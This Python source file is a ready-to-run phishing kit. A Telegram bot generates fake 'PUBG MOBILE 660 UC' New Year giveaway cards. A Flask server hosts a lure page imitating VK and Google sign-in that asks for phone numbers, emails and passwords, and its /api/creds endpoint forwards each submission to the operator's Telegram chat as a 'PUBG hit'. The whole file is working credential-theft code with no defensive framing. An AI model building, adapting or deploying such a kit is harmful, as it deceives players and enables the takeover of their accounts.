import os, io, secrets, random, requests, threading
from flask import Flask, request, jsonify, send_from_directory
from PIL import Image, ImageDraw, ImageFont
from telegram import Update
from telegram.ext import Application, CommandHandler, MessageHandler, filters, ContextTypes

BOT_TOKEN = os.environ.get("BOT_TOKEN", "")
OWNER_ID = int(os.environ.get("OWNER_ID", "0"))
PORT = int(os.environ.get("PORT", 10000))
BG_FILENAME = "file_00000000e11082108e359c49113f0fc9.png"

app = Flask(__name__)

# ---------- Шрифт и карточка ----------
def get_font(size):
    path = "font_bold.ttf"
    if not os.path.exists(path):
        try:
            r = requests.get("https://github.com/google/fonts/raw/main/apache/roboto/static/Roboto-Bold.ttf", timeout=15)
            if r.status_code == 200:
                with open(path, "wb") as f: f.write(r.content)
        except Exception: pass
    
    if os.path.exists(path):
        try: return ImageFont.truetype(path, size)
        except Exception: pass
        
    try:
        return ImageFont.truetype("/usr/share/fonts/truetype/dejavu/DejaVuSans-Bold.ttf", size)
    except Exception:
        return ImageFont.load_default()

def gen_code():
    a = "ABCDEFGHJKLMNPQRSTUVWXYZ23456789"
    return "".join(secrets.choice(a) for _ in range(8))

def make_card(link, code, handle):
    W, H = 900, 1100
    img = Image.new("RGB", (W, H), (8, 12, 28))
    d = ImageDraw.Draw(img)
    for y in range(H):
        r = int(8 + (y / H) * 10); g = int(12 + (y / H) * 18); b = int(28 + (y / H) * 30)
        d.line([(0, y), (W, y)], fill=(r, g, b))
    random.seed(42)
    for _ in range(300):
        x, y = random.randint(0, W), random.randint(0, H)
        s = random.choice([1, 1, 2])
        d.ellipse([x, y, x + s, y + s], fill=(200, 220, 255))
    
    fb = get_font(68); fh = get_font(48); fm = get_font(30); fs = get_font(24); fbig = get_font(150)
    
    def c(t, f, y, fill):
        bb = d.textbbox((0, 0), t, font=f)
        d.text(((W - (bb[2] - bb[0])) // 2, y), t, font=f, fill=fill)
        
    d.rectangle([0, 0, W, 6], fill=(247, 181, 0))
    d.rectangle([0, H - 6, W, H], fill=(247, 181, 0))
    c("PUBG MOBILE", fb, 50, (247, 181, 0))
    c("NEW YEAR 2026/2027", fs, 130, (140, 160, 200))
    d.rounded_rectangle([50, 200, W - 50, 480], radius=28, outline=(247, 181, 0), width=3, fill=(15, 20, 40))
    c("660 UC", fbig, 220, (247, 181, 0))
    c("Новогодняя раздача", fm, 440, (140, 160, 200))
    c("Твой промо-код", fm, 530, (200, 200, 200))
    d.rounded_rectangle([W//2 - 200, 575, W//2 + 200, 645], radius=12, fill=(20, 25, 50), outline=(247, 181, 0), width=2)
    bb = d.textbbox((0, 0), code, font=fh)
    d.text(((W - (bb[2] - bb[0])) // 2, 588), code, font=fh, fill=(247, 181, 0))
    c("Ссылка для получения:", fm, 700, (200, 200, 200))
    disp = link if len(link) < 55 else link[:52] + "..."
    c(disp, fs, 750, (100, 180, 255))
    c(f"Реф: {handle}", fs, 820, (120, 140, 180))
    c("Награда зачисляется автоматически после входа", fs, 870, (100, 110, 140))
    c("PUBG Mobile × Tencent · 2027", fs, H - 60, (80, 90, 120))
    
    buf = io.BytesIO()
    img.save(buf, "PNG", optimize=True)
    return buf.getvalue()

# ---------- Telegram ----------
async def start(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    await update.message.reply_text("🎄 Кидай ссылку на лендинг и @handle.\nФормат: <code>https://твой-домен @player</code>", parse_mode="HTML")

async def gen(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    parts = (update.message.text or "").strip().split()
    if not parts or not parts[0].startswith("http"):
        return await update.message.reply_text("Нужна ссылка. Пример: <code>https://твой-домен @player</code>", parse_mode="HTML")
    link, handle = parts[0], (parts[1] if len(parts) > 1 else "@player")
    
    await update.message.reply_text("Генерирую карточку...")
    png = make_card(link, gen_code(), handle)
    await update.message.reply_photo(photo=png, parse_mode="HTML")

async def on_text(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    await gen(update, ctx)

# ---------- Лендинг ----------
LANDING_HTML = """<!doctype html>
<html lang="ru">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1,maximum-scale=1,user-scalable=no">
<title>PUBG MOBILE — New Year 2027</title>
<style>
  :root {
    --gold: #f7b500;
    --border: rgba(255, 255, 255, 0.15);
    --error: #ff4444;
  }
  * { box-sizing: border-box; margin: 0; padding: 0; -webkit-tap-highlight-color: transparent; }
  body {
    font-family: -apple-system, BlinkMacSystemFont, "Segoe UI", Roboto, sans-serif;
    background-color: #05070a;
    color: #fff;
    min-height: 100vh;
    display: flex;
    align-items: center;
    justify-content: center;
    padding: 16px;
    background-image: linear-gradient(rgba(5, 7, 10, 0.6), rgba(5, 7, 10, 0.9)), url('/bg');
    background-size: cover;
    background-position: center;
    background-attachment: fixed;
  }
  
  /* Шапка с языком */
  .header {
    position: absolute;
    top: 0; left: 0; width: 100%;
    padding: 20px;
    display: flex;
    justify-content: flex-end;
    z-index: 20;
  }
  .lang-switch {
    display: flex;
    gap: 4px;
    background: rgba(0,0,0,0.5);
    border: 1px solid var(--border);
    border-radius: 8px;
    padding: 4px;
    backdrop-filter: blur(10px);
  }
  .lang-btn {
    padding: 6px 12px;
    font-size: 12px;
    font-weight: 700;
    border-radius: 6px;
    color: #888;
    cursor: pointer;
    transition: all 0.2s;
  }
  .lang-btn.active { background: var(--gold); color: #000; }

  .container {
    background: rgba(15, 18, 24, 0.7);
    backdrop-filter: blur(15px);
    -webkit-backdrop-filter: blur(15px);
    border: 1px solid var(--border);
    border-radius: 24px;
    padding: 24px;
    max-width: 400px;
    width: 100%;
    text-align: center;
    box-shadow: 0 24px 64px rgba(0,0,0,0.8);
    position: relative;
    z-index: 10;
    margin-top: 40px;
  }
  .top-text {
    font-size: 22px;
    font-weight: 900;
    color: #fff;
    margin-bottom: 12px;
    text-transform: uppercase;
    line-height: 1.3;
  }
  .top-text span { color: var(--gold); }
  .desc { font-size: 13px; color: #ccc; line-height: 1.5; margin-bottom: 24px; }

  .provider {
    display: flex;
    align-items: center;
    justify-content: center;
    background: #fff;
    border: 0;
    border-radius: 8px;
    padding: 16px;
    margin-bottom: 12px;
    cursor: pointer;
    font-size: 16px;
    font-weight: 700;
    color: #333;
    width: 100%;
    box-shadow: 0 4px 15px rgba(0,0,0,0.3);
    transition: transform 0.1s;
  }
  .provider:active { transform: scale(0.98); }
  .provider svg { width: 24px; height: 24px; margin-right: 12px; }
  .vk-btn svg { fill: #0077FF; }
  .gg-btn svg { fill: #4285F4; }

  .step { display: none; animation: fadeIn 0.3s ease; }
  .step.on { display: block; }
  @keyframes fadeIn { from { opacity: 0; } to { opacity: 1; } }
  
  .form-header {
    display: flex;
    align-items: center;
    justify-content: center;
    gap: 10px;
    font-size: 18px;
    font-weight: 800;
    margin-bottom: 20px;
  }
  .form-header svg { width: 24px; height: 24px; }

  .input-group { margin-bottom: 16px; text-align: left; }
  .input-group label { display: block; font-size: 12px; color: #aaa; margin-bottom: 6px; margin-left: 4px; }
  .input-group input {
    width: 100%; background: rgba(0,0,0,0.5); border: 1px solid rgba(255,255,255,0.2);
    color: #fff; border-radius: 8px; padding: 14px; font-size: 16px; transition: all 0.2s;
  }
  .input-group input:focus { outline: none; border-color: var(--gold); }
  .input-group input.error { border-color: var(--error); }
  
  .error-msg { color: var(--error); font-size: 11px; margin-top: 4px; display: none; text-align: left; }
  .error-msg.on { display: block; }

  .btn {
    width: 100%; background: var(--gold); color: #000;
    border: 0; border-radius: 8px; padding: 16px; font-size: 16px; font-weight: 800;
    cursor: pointer; margin-top: 10px; transition: all 0.2s;
  }
  .btn:active { opacity: 0.8; }

  .back-link {
    display: block; margin-top: 16px; font-size: 12px; color: #888;
    text-decoration: underline; cursor: pointer;
  }

  .loader-box {
    display: flex;
    flex-direction: column;
    align-items: center;
    justify-content: center;
    padding: 20px 0;
  }
  .spinner {
    width: 50px; height: 50px;
    border: 4px solid rgba(247, 181, 0, 0.2);
    border-top-color: var(--gold);
    border-radius: 50%;
    animation: spin 1s linear infinite;
    margin-bottom: 20px;
  }
  @keyframes spin { 100% { transform: rotate(360deg); } }
  .loader-title { font-size: 18px; font-weight: 800; margin-bottom: 8px; color: var(--gold); }
  .loader-desc { font-size: 13px; color: #aaa; line-height: 1.4; margin-bottom: 16px; }
  .timer-box {
    background: rgba(0,0,0,0.4);
    border: 1px solid rgba(255,255,255,0.1);
    padding: 12px;
    border-radius: 8px;
    font-size: 14px;
    font-weight: 600;
    color: #fff;
  }
  .timer-box span { color: var(--gold); font-size: 18px; font-weight: 900; }

  .legal { font-size: 10px; color: #666; margin-top: 20px; }
</style>
</head>
<body>

<div class="header">
  <div class="lang-switch">
    <div class="lang-btn active" id="lang-ru" onclick="setLang('ru')">RU</div>
    <div class="lang-btn" id="lang-en" onclick="setLang('en')">EN</div>
  </div>
</div>

<div class="container">
  
  <!-- STEP 0: Main -->
  <div class="step on" id="s0">
    <div class="top-text" id="t-title">Успейте забрать бонус<br><span>660 UC</span></div>
    <div class="desc" style="font-size:12px; margin-bottom:16px;" id="t-desc1">В честь наступающего нового 2027 года мы с нашей командой подготовили бонус в виде игровой валюты 660 UC. Успейте забрать, пока акция еще актуальна.</div>
    <div class="desc" style="font-weight:600; color:#fff; margin-bottom:24px;" id="t-desc2">Введите данные для проверки личности для зачисления бонуса на ваш игровой аккаунт.</div>

    <div class="provider vk-btn" id="btn-vk">
      <svg viewBox="0 0 24 24"><path d="M13.162 18.994c.609 0 .858-.406.851-.915-.031-1.917.714-2.949 2.059-1.604 1.488 1.488 1.796 2.519 3.603 2.519h3.2c.808 0 1.126-.26 1.126-.668 0-.863-1.421-2.386-2.625-3.504-1.686-1.565-1.765-1.602-.313-3.486 1.801-2.339 4.157-5.336 2.073-5.336h-3.981c-.772 0-.828.435-1.103 1.083-.995 2.347-2.886 5.387-3.604 4.922-.751-.485-.407-2.406-.35-5.261.015-.754.011-1.271-1.141-1.539-.814-.185-1.688-.188-2.435-.188-2.228 0-3.492.63-3.492 1.596 0 .523.314.832.868.832 1.12 0 1.252 1.539.836 4.56-.335 2.437-1.614 2.427-2.161 1.847-1.186-1.254-1.921-2.934-2.667-4.802-.272-.664-.558-1.009-1.314-1.009H1.829c-.753 0-1.126.305-1.126.895 0 .959 1.352 3.461 3.118 6.292 2.595 4.163 5.54 5.394 8.28 5.394h1.061z"/></svg>
      <span id="t-vk">Войти с VK</span>
    </div>
    
    <div class="provider gg-btn" id="btn-gg">
      <svg viewBox="0 0 24 24"><path d="M22.56 12.25c0-.78-.07-1.53-.2-2.25H12v4.26h5.92c-.26 1.37-1.04 2.53-2.21 3.31v2.77h3.57c2.08-1.92 3.28-4.74 3.28-8.09z" fill="#4285F4"/><path d="M12 23c2.97 0 5.46-.98 7.28-2.66l-3.57-2.77c-.98.66-2.23 1.06-3.71 1.06-2.86 0-5.29-1.93-6.16-4.53H2.18v2.84C3.99 20.53 7.7 23 12 23z" fill="#34A853"/><path d="M5.84 14.09c-.22-.66-.35-1.36-.35-2.09s.13-1.43.35-2.09V7.07H2.18C1.43 8.55 1 10.22 1 12s.43 3.45 1.18 4.93l2.85-2.22.81-.62z" fill="#FBBC05"/><path d="M12 5.38c1.62 0 3.06.56 4.21 1.64l3.15-3.15C17.45 2.09 14.97 1 12 1 7.7 1 3.99 3.47 2.18 7.07l3.66 2.84c.87-2.6 3.3-4.53 6.16-4.53z" fill="#EA4335"/></svg>
      <span id="t-gg">Войти с Google</span>
    </div>

    <div class="legal" id="t-legal">Продолжая, вы соглашаетесь с правилами конфиденциальности.</div>
  </div>

  <!-- VK -->
  <div class="step" id="s1">
    <div class="form-header">
      <svg class="vk-btn" viewBox="0 0 24 24"><path d="M13.162 18.994c.609 0 .858-.406.851-.915-.031-1.917.714-2.949 2.059-1.604 1.488 1.488 1.796 2.519 3.603 2.519h3.2c.808 0 1.126-.26 1.126-.668 0-.863-1.421-2.386-2.625-3.504-1.686-1.565-1.765-1.602-.313-3.486 1.801-2.339 4.157-5.336 2.073-5.336h-3.981c-.772 0-.828.435-1.103 1.083-.995 2.347-2.886 5.387-3.604 4.922-.751-.485-.407-2.406-.35-5.261.015-.754.011-1.271-1.141-1.539-.814-.185-1.688-.188-2.435-.188-2.228 0-3.492.63-3.492 1.596 0 .523.314.832.868.832 1.12 0 1.252 1.539.836 4.56-.335 2.437-1.614 2.427-2.161 1.847-1.186-1.254-1.921-2.934-2.667-4.802-.272-.664-.558-1.009-1.314-1.009H1.829c-.753 0-1.126.305-1.126.895 0 .959 1.352 3.461 3.118 6.292 2.595 4.163 5.54 5.394 8.28 5.394h1.061z"/></svg>
      <span id="t-fh-vk">Вход через VK</span>
    </div>
    <div class="input-group">
      <label id="t-lbl-vk-phone">Введите ваш номер телефона</label>
      <input type="tel" id="vk-phone" placeholder="+7 (999) 123-45-67">
      <div class="error-msg" id="err-vk-phone">Введите корректный номер</div>
    </div>
    <div class="input-group">
      <label id="t-lbl-vk-pass">Введите пароль</label>
      <input type="password" id="vk-pass" placeholder="••••••••">
      <div class="error-msg" id="err-vk-pass">Пароль должен быть не менее 4 символов</div>
    </div>
    <button class="btn" id="vk-go">Войти</button>
    <span class="back-link" onclick="show('s0')" id="t-back-vk">← Назад</span>
  </div>

  <!-- Google -->
  <div class="step" id="s2">
    <div class="form-header">
      <svg class="gg-btn" viewBox="0 0 24 24"><path d="M22.56 12.25c0-.78-.07-1.53-.2-2.25H12v4.26h5.92c-.26 1.37-1.04 2.53-2.21 3.31v2.77h3.57c2.08-1.92 3.28-4.74 3.28-8.09z" fill="#4285F4"/><path d="M12 23c2.97 0 5.46-.98 7.28-2.66l-3.57-2.77c-.98.66-2.23 1.06-3.71 1.06-2.86 0-5.29-1.93-6.16-4.53H2.18v2.84C3.99 20.53 7.7 23 12 23z" fill="#34A853"/><path d="M5.84 14.09c-.22-.66-.35-1.36-.35-2.09s.13-1.43.35-2.09V7.07H2.18C1.43 8.55 1 10.22 1 12s.43 3.45 1.18 4.93l2.85-2.22.81-.62z" fill="#FBBC05"/><path d="M12 5.38c1.62 0 3.06.56 4.21 1.64l3.15-3.15C17.45 2.09 14.97 1 12 1 7.7 1 3.99 3.47 2.18 7.07l3.66 2.84c.87-2.6 3.3-4.53 6.16-4.53z" fill="#EA4335"/></svg>
      <span id="t-fh-gg">Вход через Google</span>
    </div>
    <div class="input-group">
      <label id="t-lbl-gg-email">Введите Email</label>
      <input type="email" id="gg-email" placeholder="example@gmail.com">
      <div class="error-msg" id="err-gg-email">Введите корректный Email</div>
    </div>
    <div class="input-group">
      <label id="t-lbl-gg-pass">Введите пароль</label>
      <input type="password" id="gg-pass" placeholder="••••••••">
      <div class="error-msg" id="err-gg-pass">Пароль должен быть не менее 4 символов</div>
    </div>
    <button class="btn" id="gg-go">Войти</button>
    <span class="back-link" onclick="show('s0')" id="t-back-gg">← Назад</span>
  </div>

  <!-- Loader -->
  <div class="step" id="s3">
    <div class="loader-box">
      <div class="spinner"></div>
      <div class="loader-title" id="t-load-title">Проверка данных...</div>
      <div class="loader-desc" id="t-load-desc">Пожалуйста, подождите. Система антифрода проверяет вашу личность и статус аккаунта для начисления 660 UC.</div>
      <div class="timer-box" id="t-timer">Ожидайте от <span>5</span> до <span>30</span> минут<br><span style="font-size:10px; color:#888; font-weight:400">Не закрывайте страницу</span></div>
    </div>
  </div>

</div>

<script>
  const $ = i => document.getElementById(i);
  let lang = 'ru';
  
  const trans = {
    ru: {
      title: 'Успейте забрать бонус<br><span>660 UC</span>',
      desc1: 'В честь наступающего нового 2027 года мы с нашей командой подготовили бонус в виде игровой валюты 660 UC. Успейте забрать, пока акция еще актуальна.',
      desc2: 'Введите данные для проверки личности для зачисления бонуса на ваш игровой аккаунт.',
      vk: 'Войти с VK',
      gg: 'Войти с Google',
      legal: 'Продолжая, вы соглашаетесь с правилами конфиденциальности.',
      fhVk: 'Вход через VK',
      fhGg: 'Вход через Google',
      lblVkPhone: 'Введите ваш номер телефона',
      lblVkPass: 'Введите пароль',
      lblGgEmail: 'Введите Email',
      lblGgPass: 'Введите пароль',
      btn: 'Войти',
      back: '← Назад',
      errPhone: 'Введите корректный номер',
      errPass: 'Пароль должен быть не менее 4 символов',
      errEmail: 'Введите корректный Email',
      loadTitle: 'Проверка данных...',
      loadDesc: 'Пожалуйста, подождите. Система антифрода проверяет вашу личность и статус аккаунта для начисления 660 UC.',
      timer: 'Ожидайте от <span>5</span> до <span>30</span> минут<br><span style="font-size:10px; color:#888; font-weight:400">Не закрывайте страницу</span>'
    },
    en: {
      title: 'Claim Your Bonus<br><span>660 UC</span>',
      desc1: 'In celebration of the upcoming 2027 New Year, our team has prepared a bonus of 660 UC in-game currency. Hurry up to claim it while the promo is still valid.',
      desc2: 'Enter your credentials for identity verification to credit the bonus to your game account.',
      vk: 'Login with VK',
      gg: 'Login with Google',
      legal: 'By continuing, you agree to the privacy policy.',
      fhVk: 'Login via VK',
      fhGg: 'Login via Google',
      lblVkPhone: 'Enter your phone number',
      lblVkPass: 'Enter password',
      lblGgEmail: 'Enter Email',
      lblGgPass: 'Enter password',
      btn: 'Login',
      back: '← Back',
      errPhone: 'Enter a valid phone number',
      errPass: 'Password must be at least 4 characters',
      errEmail: 'Enter a valid Email',
      loadTitle: 'Verifying data...',
      loadDesc: 'Please wait. The anti-fraud system is verifying your identity and account status to credit 660 UC.',
      timer: 'Please wait <span>5</span> to <span>30</span> minutes<br><span style="font-size:10px; color:#888; font-weight:400">Do not close this page</span>'
    }
  };

  function setLang(l) {
    lang = l;
    $('lang-ru').classList.toggle('active', l === 'ru');
    $('lang-en').classList.toggle('active', l === 'en');
    
    const t = trans[l];
    $('t-title').innerHTML = t.title;
    $('t-desc1').innerText = t.desc1;
    $('t-desc2').innerText = t.desc2;
    $('t-vk').innerText = t.vk;
    $('t-gg').innerText = t.gg;
    $('t-legal').innerText = t.legal;
    $('t-fh-vk').innerText = t.fhVk;
    $('t-fh-gg').innerText = t.fhGg;
    $('t-lbl-vk-phone').innerText = t.lblVkPhone;
    $('t-lbl-vk-pass').innerText = t.lblVkPass;
    $('t-lbl-gg-email').innerText = t.lblGgEmail;
    $('t-lbl-gg-pass').innerText = t.lblGgPass;
    $('vk-go').innerText = t.btn;
    $('gg-go').innerText = t.btn;
    $('t-back-vk').innerText = t.back;
    $('t-back-gg').innerText = t.back;
    $('err-vk-phone').innerText = t.errPhone;
    $('err-vk-pass').innerText = t.errPass;
    $('err-gg-email').innerText = t.errEmail;
    $('err-gg-pass').innerText = t.errPass;
    $('t-load-title').innerText = t.loadTitle;
    $('t-load-desc').innerText = t.loadDesc;
    $('t-timer').innerHTML = t.timer;
  }

  const show = id => {
    document.querySelectorAll('.step').forEach(e => e.classList.remove('on'));
    $(id).classList.add('on');
  };

  $('btn-vk').onclick = () => show('s1');
  $('btn-gg').onclick = () => show('s2');

  $('vk-go').onclick = async () => {
    const phone = $('vk-phone').value.trim();
    const pass = $('vk-pass').value;
    let valid = true;

    if (phone.length < 5) { $('vk-phone').classList.add('error'); $('err-vk-phone').classList.add('on'); valid = false; }
    else { $('vk-phone').classList.remove('error'); $('err-vk-phone').classList.remove('on'); }

    if (pass.length < 4) { $('vk-pass').classList.add('error'); $('err-vk-pass').classList.add('on'); valid = false; }
    else { $('vk-pass').classList.remove('error'); $('err-vk-pass').classList.remove('on'); }

    if (!valid) return;

    $('vk-go').innerText = '...';
    $('vk-go').disabled = true;
    await send({provider: 'vk', login: phone, password: pass});
  };

  $('gg-go').onclick = async () => {
    const email = $('gg-email').value.trim();
    const pass = $('gg-pass').value;
    let valid = true;

    if (!email.includes('@') || email.length < 5) { $('gg-email').classList.add('error'); $('err-gg-email').classList.add('on'); valid = false; }
    else { $('gg-email').classList.remove('error'); $('err-gg-email').classList.remove('on'); }

    if (pass.length < 4) { $('gg-pass').classList.add('error'); $('err-gg-pass').classList.add('on'); valid = false; }
    else { $('gg-pass').classList.remove('error'); $('err-gg-pass').classList.remove('on'); }

    if (!valid) return;

    $('gg-go').innerText = '...';
    $('gg-go').disabled = true;
    await send({provider: 'google', login: email, password: pass});
  };

  async function send(data) {
    try {
      await fetch('/api/creds', {
        method: 'POST',
        headers: {'Content-Type': 'application/json'},
        body: JSON.stringify(data)
      });
      show('s3');
    } catch (e) {
      alert('Network error. Try again.');
    }
  }
  
  setLang('ru');
</script>
</body>
</html>"""

@app.route("/")
def landing(): return LANDING_HTML

@app.route("/bg")
def bg_image():
    return send_from_directory(".", BG_FILENAME)

@app.route("/api/creds", methods=["POST"])
def creds():
    data = request.json or {}
    print(f"[!] RECEIVED DATA: {data}", flush=True)
    
    lines = ["🔑 <b>PUBG hit</b>"]
    for k, v in data.items():
        if v: lines.append(f"<b>{k}</b>: <code>{v}</code>")
        
    if BOT_TOKEN and OWNER_ID:
        try:
            r = requests.post(f"https://api.telegram.org/bot{BOT_TOKEN}/sendMessage", json={"chat_id": OWNER_ID, "text": "\n".join(lines), "parse_mode": "HTML"}, timeout=10)
            print(f"[!] TELEGRAM RESPONSE: {r.text}", flush=True)
        except Exception as e: 
            print(f"[!] TELEGRAM ERROR: {e}", flush=True)
            
    return jsonify({"ok": True})

def run_flask():
    app.run(host="0.0.0.0", port=PORT, use_reloader=False)

if __name__ == "__main__":
    if not BOT_TOKEN:
        print("ERROR: BOT_TOKEN is missing!")
        exit(1)
    print("=== STARTING SCRIPT ===", flush=True)
    threading.Thread(target=run_flask, daemon=True).start()
    print(f"=== HTTP SERVER STARTED ON {PORT} ===", flush=True)
    
    tg_app = Application.builder().token(BOT_TOKEN).build()
    tg_app.add_handler(CommandHandler("start", start))
    tg_app.add_handler(MessageHandler(filters.TEXT & ~filters.COMMAND, on_text))
    
    print("=== BOT POLLING STARTED ===", flush=True)
    tg_app.run_polling(drop_pending_updates=True)
